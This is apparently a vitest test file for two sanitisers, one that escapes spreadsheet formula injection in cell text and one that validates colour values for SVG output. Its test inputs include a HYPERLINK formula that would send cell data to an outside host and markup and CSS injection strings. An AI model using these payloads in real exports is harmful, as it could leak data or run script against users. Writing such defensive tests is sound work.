import { describe, expect, it } from 'vitest'
import { plainCell, safeColor } from './svgText'

describe('plainCell', () => {
  it('leaves numbers and ordinary text alone', () => {
    for (const s of ['12', '-0.35', '+4', '1e-5', '-1.2E+3', '.5', '45.2%', 'CD4+', 'A=B', ''])
      expect(plainCell(s)).toBe(s)
  })
  it('marks text a spreadsheet would run as a formula', () => {
    expect(plainCell('=HYPERLINK("https://x.example/?"&A2,"details")')).toMatch(/^'=/)
    expect(plainCell('@SUM(A1)')).toBe("'@SUM(A1)")
    expect(plainCell('+cmd')).toBe("'+cmd")
    expect(plainCell('-ve control')).toBe("'-ve control")
    expect(plainCell('-1+1')).toBe("'-1+1")
  })
})

describe('safeColor', () => {
  it('keeps colours and replaces anything else', () => {
    for (const c of [
      '#fff',
      '#1f77b4',
      '#1f77b480',
      'teal',
      'rgb(1, 2, 3)',
      'hsl(210 50% 40% / 0.5)',
      'var(--fs-accent)',
    ])
      expect(safeColor(c, '#000')).toBe(c)
    for (const c of [
      '#000"/><script>',
      'url(https://example.org/x)',
      'red;background:url(x)',
      '',
      5,
      undefined,
    ])
      expect(safeColor(c, '#000')).toBe('#000')
  })
})
